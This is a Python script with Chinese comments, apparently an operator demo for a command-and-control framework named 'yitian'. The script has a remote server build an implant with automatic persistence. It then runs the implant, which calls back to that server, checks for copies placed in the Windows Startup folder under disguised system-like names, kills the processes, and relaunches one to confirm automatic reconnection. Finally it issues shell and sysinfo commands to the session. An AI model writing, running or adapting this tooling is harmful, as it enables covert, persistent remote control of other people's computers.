# -*- coding: utf-8 -*-
"""给操作员看的持久化演示，每一步都打印出来。

流程：服务器生成载荷 -> 本机跑起来 -> 上线 -> 确认启动项落地
      -> 全杀 -> 模拟登录拉起 -> 自动回连 -> 下发命令看真实输出

跑完不删，留着给操作员复跑。
用法：python tools/persist_demo.py
"""
import json
import os
import subprocess
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.join(ROOT, "tools"))

from _env import _load_dotenv

_load_dotenv()

import paramiko

HOST = os.environ["YJ_HOST"]
SSH_PORT = int(os.environ["YJ_SSH_PORT"])
SSH_USER = os.environ["YJ_SSH_USER"]
SSH_PWD = os.environ["YJ_SSH_PWD"]
REMOTE = "/opt/yitian"
NAME = "demo"
LOCAL_DIR = os.path.expanduser("~/.yitian/payloads")
STARTUP = os.path.join(os.environ["APPDATA"],
                       r"Microsoft\Windows\Start Menu\Programs\Startup")

TOKEN = ""


def connect():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=SSH_PORT, username=SSH_USER, password=SSH_PWD,
              timeout=45, banner_timeout=45, auth_timeout=45,
              look_for_keys=False, allow_agent=False)
    return c


def run(c, cmd, timeout=180):
    _, o, e = c.exec_command(cmd, timeout=timeout)
    return (o.read().decode("utf-8", "replace").strip(),
            e.read().decode("utf-8", "replace").strip())


def api(c, path, method="GET", body=None):
    """走 SSH 在服务器本机 curl。5000 端口公网没放行，直连会超时。"""
    data = ""
    if body is not None:
        data = " -H 'Content-Type: application/json' -d '%s'" % json.dumps(body)
    cmd = ("curl -s -m 15 -X %s%s -H 'Authorization: Bearer %s' "
           "http://127.0.0.1:5000%s" % (method, data, TOKEN, path))
    out, _ = run(c, cmd, timeout=40)
    try:
        return json.loads(out) if out else {}
    except ValueError:
        return {}


def live(c):
    return [s for s in api(c, "/api/v2/sessions").get("sessions", [])
            if s.get("alive")]


def copies():
    """启动目录里的载荷副本。按伪装命名认，不按体积。"""
    stems = ("CacheMgr", "IconCache", "ThumbCache", "OfficeTele", "LiveTile",
             "PrintSpool", "RecentHost", "WerReport", "AppCrashRep")
    out = []
    for f in os.listdir(STARTUP):
        fp = os.path.join(STARTUP, f)
        if not os.path.isfile(fp) or not f.lower().endswith(".exe"):
            continue
        if any(f.startswith(s) for s in stems):
            out.append((fp, os.path.getmtime(fp)))
    out.sort(key=lambda x: -x[1])
    return out


def kill_all():
    ps = ("Get-Process -ErrorAction SilentlyContinue | "
          "Where-Object { $_.Path -and ($_.Path -like '*\\Startup\\*' "
          "-or $_.Path -like '*\\.yitian\\payloads\\*') } | "
          "ForEach-Object { Write-Output ('    杀掉 pid=' + $_.Id); "
          "Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue }")
    subprocess.run(["powershell", "-NoProfile", "-Command", ps])


def main():
    global TOKEN

    c = connect()
    out, _ = run(c, "cat /root/.yitian/server.json")
    cfg = json.loads(out)
    TOKEN = cfg["api_token"]
    tcp_port = cfg.get("tcp_port", 18443)

    print("=" * 64)
    print(" 持久化演示")
    print("=" * 64)

    print()
    print("[1/7] 服务器编译载荷")
    print("      目标 %s:%s，自动装启动项" % (HOST, tcp_port))
    cmd = ("cd %s && /usr/bin/python3 -m yitian.server.cli gen "
           "--host %s --port %s --transport tcp --mode session "
           "--sleep 2 --jitter 10 --autopersist --persist-method auto "
           "--name %s" % (REMOTE, HOST, tcp_port, NAME))
    out, err = run(c, cmd, timeout=300)
    for line in (out or err).strip().split("\n"):
        if "build_id" in line or "大小" in line or "编译器" in line:
            print("      " + line.strip())

    print()
    print("[2/7] 下载到本机并运行")
    os.makedirs(LOCAL_DIR, exist_ok=True)
    local_p = os.path.join(LOCAL_DIR, NAME + ".exe")
    sftp = c.open_sftp()
    sftp.get("/root/.yitian/payloads/%s.exe" % NAME, local_p)
    sftp.close()
    print("      %s  %d 字节" % (os.path.basename(local_p),
                                 os.path.getsize(local_p)))
    before = {s.get("id") for s in live(c)}
    subprocess.Popen([local_p], stdin=subprocess.DEVNULL,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     close_fds=True, creationflags=0x00000008 | 0x00000200)

    print()
    print("[3/7] 等它上线")
    sid = None
    for i in range(30):
        time.sleep(2)
        for s in live(c):
            if s.get("id") not in before:
                sid = s["id"]
                print("      已上线 %ds  session=%s" % ((i + 1) * 2, sid))
                print("      主机 %s  用户 %s"
                      % (s.get("hostname"), s.get("username")))
                print("      版本 %s  传输 %s"
                      % (s.get("meta", {}).get("ver"), s.get("transport")))
                break
        if sid:
            break
    if not sid:
        print("      没上线，检查网络")
        c.close()
        return 1

    print()
    print("[4/7] 确认启动项落地")
    time.sleep(8)
    cp = copies()
    print("      启动目录副本 %d 个" % len(cp))
    for fp, _ in cp:
        print("        %s  %d 字节" % (os.path.basename(fp),
                                       os.path.getsize(fp)))

    print()
    print("[5/7] 全部杀掉（模拟关机）")
    kill_all()
    time.sleep(10)
    n = len(live(c))
    print("      剩余在线 %d 个" % n)

    print()
    print("[6/7] 模拟用户登录，从启动项拉起")
    cp = copies()
    if not cp:
        print("      没有副本，持久化没装上")
        c.close()
        return 1
    target = cp[0][0]
    print("      执行 %s" % os.path.basename(target))
    subprocess.Popen([target], stdin=subprocess.DEVNULL,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     close_fds=True, creationflags=0x00000008 | 0x00000200)

    back = None
    for i in range(25):
        time.sleep(2)
        ls = live(c)
        if ls:
            back = ls[0]
            print("      自动回连成功 %ds  pid=%s"
                  % ((i + 1) * 2, back.get("pid")))
            break
    if not back:
        print("      没回连")
        c.close()
        return 1

    print()
    print("[7/7] 下发命令，看真实输出")
    sid = back["id"]
    for name, args in (("pwd", {}), ("shell", {"cmd": "whoami"}),
                       ("sysinfo", {})):
        r = api(c, "/api/v2/task", "POST",
                {"session": sid, "cmd": name, "args": args})
        tid = r.get("task_id")
        if not tid:
            print("      %-8s 投递失败" % name)
            continue
        for _ in range(25):
            time.sleep(2)
            t = api(c, "/api/v2/tasks/%s" % tid)
            if t.get("status") in (2, 3):
                txt = (t.get("output") or "").replace("\r", "").strip()
                first = txt.split("\n")[0][:70] if txt else "(空)"
                mark = "OK" if t.get("status") == 2 else "超时"
                print("      %-8s [%s] %s" % (name, mark, first))
                break

    print()
    print("=" * 64)
    print(" 演示结束。启动目录里现在有 %d 个副本，杀掉进程后重新登录会自动回连。"
          % len(copies()))
    print("=" * 64)
    c.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
